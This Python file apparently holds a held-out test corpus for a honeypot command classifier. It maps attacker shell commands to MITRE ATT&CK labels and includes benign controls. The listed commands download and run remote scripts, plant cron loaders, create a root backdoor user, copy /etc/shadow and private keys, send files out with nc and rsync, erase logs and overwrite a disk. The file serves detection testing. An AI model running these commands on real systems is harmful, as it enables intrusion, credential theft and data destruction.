"""
Held-out evaluation corpus.

PURPOSE AND DISCIPLINE
This corpus exists to answer a question the development corpus cannot:
does the rule set generalise to attacker behaviour it was not built against?

The rules were frozen before these commands were written. The commands were
chosen to be *structurally different* from the development set on purpose:

  * chained with `&&` and `;` rather than issued one at a time
  * using busybox, chattr, chpasswd, sed -i, awk -- utilities absent from
    the development corpus entirely
  * written in the forms that appear in real Cowrie and Dionaea logs
    (Mirai-family loaders, cryptominer installers, uid-0 backdoor creation)
  * including obfuscated and indirect phrasings of familiar techniques

Labels follow MITRE ATT&CK definitions, not the HoneyMind rule set.

CRITICAL RULE: the rules must NOT be edited in response to what this corpus
reveals. Doing so would convert it into a second development set and destroy
the only honest generalisation number in the project. Misses are reported as
findings, not fixed.
"""

from __future__ import annotations

HELDOUT: list[tuple[str, list[str]]] = [
    # -- Loader / dropper chains (Mirai and friends) ----------------------
    (
        "cd /tmp && wget http://45.9.148.99/a.sh && chmod 777 a.sh && sh a.sh",
        ["T1105", "T1059.004", "T1222.002"],
    ),
    ("busybox wget http://45.9.148.99/bins/x86 -O - > /tmp/.d", ["T1105"]),
    ("curl -fsSL http://install.evil.tld/setup | sh", ["T1105", "T1059.004"]),
    ("wget -q -O- http://1.2.3.4/x.sh | bash -s", ["T1105", "T1059.004"]),
    ("mkdir -p /var/tmp/.sysd && cd /var/tmp/.sysd", ["T1083"]),
    ("nohup /tmp/.sysd >/dev/null 2>&1 &", ["T1059.004"]),
    # -- Cryptominer installation -----------------------------------------
    ("pkill -9 kdevtmpfsi; pkill -9 xmrig", ["T1489"]),
    ("ps -ef | grep -v grep | grep xmrig", ["T1057"]),
    ("./xmrig -o stratum+tcp://pool.minexmr.com:4444 -u 4AB1x", ["T1496"]),
    ("echo 0 > /proc/sys/kernel/randomize_va_space", ["T1562.001"]),
    # -- Persistence, unusual forms ----------------------------------------
    ("echo '*/5 * * * * curl -s http://1.2.3.4/c|sh' >> /var/spool/cron/root", ["T1053.003"]),
    ("chattr -ia /etc/crontab", ["T1222.002"]),
    ("sed -i 's/PermitRootLogin no/PermitRootLogin yes/' /etc/ssh/sshd_config", ["T1098.004"]),
    ("useradd -o -u 0 -g 0 -M -d /root -s /bin/bash sysadm", ["T1136.001"]),
    ("echo 'root:Passw0rd!' | chpasswd", ["T1098"]),
    ("cat pub.key >> /root/.ssh/authorized_keys", ["T1098.004"]),
    # -- Discovery, unusual forms ------------------------------------------
    ("awk -F: '$3==0{print $1}' /etc/passwd", ["T1087.001"]),
    ("getent shadow", ["T1003.008"]),
    ("cat /proc/cpuinfo | grep name | wc -l", ["T1082"]),
    ("dmidecode -s system-product-name", ["T1082"]),
    ("cat /sys/class/dmi/id/product_name", ["T1497"]),
    ("netstat -antp | grep ESTAB", ["T1049"]),
    ("ss -anp | grep ':22'", ["T1049"]),
    ("lsattr /etc/passwd", ["T1083"]),
    ("find / -name '*.pem' -o -name '*.key' 2>/dev/null", ["T1552.004", "T1083"]),
    ("last -a | head -20", ["T1033"]),
    ("cat /etc/*-release", ["T1082"]),
    # -- Credential access, unusual forms ----------------------------------
    ("cp /etc/shadow /tmp/.s && chmod 644 /tmp/.s", ["T1003.008", "T1222.002"]),
    ("cat /root/.ssh/id_rsa", ["T1552.004"]),
    ("grep -rn 'BEGIN RSA PRIVATE KEY' /home", ["T1552.004"]),
    ("find /var/www -name '.env' -exec cat {} +", ["T1552.001", "T1083"]),
    ("openssl passwd -1 -salt xyz Passw0rd", ["T1003.008"]),
    # -- Defence evasion, unusual forms ------------------------------------
    ("service iptables stop", ["T1562.004"]),
    ("systemctl disable --now firewalld", ["T1562.004"]),
    ("export HISTFILE=/dev/null", ["T1070.003"]),
    ("ln -sf /dev/null ~/.bash_history", ["T1070.003"]),
    ("truncate -s 0 /var/log/wtmp", ["T1070.002"]),
    ("shred -u /var/log/secure", ["T1070.002", "T1070.004"]),
    ("echo 'aWQ7d2hvYW1p' | base64 -d | sh", ["T1140", "T1059.004"]),
    ("mv /tmp/miner /tmp/.systemd-private", ["T1036"]),
    # -- Privilege escalation, unusual forms -------------------------------
    ("find / -user root -perm -u=s -type f 2>/dev/null", ["T1548.001"]),
    ("cat /etc/sudoers.d/*", ["T1548.003"]),
    ("sudo -n true 2>/dev/null && echo yes", ["T1548.003"]),
    # -- Lateral movement / exfiltration -----------------------------------
    ("for h in $(cat ~/.ssh/known_hosts); do ssh $h uptime; done", ["T1021.004", "T1552.004"]),
    ("tar -cf - /var/www | nc 1.2.3.4 9999", ["T1560.001", "T1571"]),
    ("rsync -az /var/backups/ backup@1.2.3.4:/loot/", ["T1048", "T1105"]),
    # -- Impact --------------------------------------------------------------
    ("dd if=/dev/urandom of=/dev/sda bs=1M count=100", ["T1485"]),
    ("systemctl stop mysqld", ["T1489"]),
    # -- Benign held-out controls (must map to nothing) ---------------------
    ("echo $PATH", []),
    ("cd -", []),
    ("printf 'hello\\n'", []),
    ("date +%s", []),
    ("sleep 5", []),
    ("type ls", []),
    ("pwd -P", []),
    ("unalias ll", []),
    ("tput cols", []),
    ("stty -a", []),
]
